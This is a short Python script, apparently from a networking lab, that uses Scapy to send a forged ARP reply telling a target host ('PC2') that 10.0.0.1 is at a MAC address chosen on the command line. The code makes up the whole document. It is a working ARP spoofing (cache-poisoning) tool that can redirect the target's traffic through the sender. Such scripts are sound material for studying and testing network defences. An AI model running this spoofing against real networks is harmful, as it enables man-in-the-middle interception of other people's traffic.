# Надсилає ARP-reply (opcode 2): "10.0.0.1 is at <нова MAC>" на адресу PC2
import sys
from scapy.all import Ether, ARP, sendp
new_mac, target_ip, target_mac = sys.argv[1], sys.argv[2], sys.argv[3]
pkt = Ether(src=new_mac, dst=target_mac) / ARP(op=2, hwsrc=new_mac, psrc="10.0.0.1", hwdst=target_mac, pdst=target_ip)
sendp(pkt, iface="eth0", verbose=False)
print(f"sent ARP reply: 10.0.0.1 is at {new_mac} -> {target_ip}")
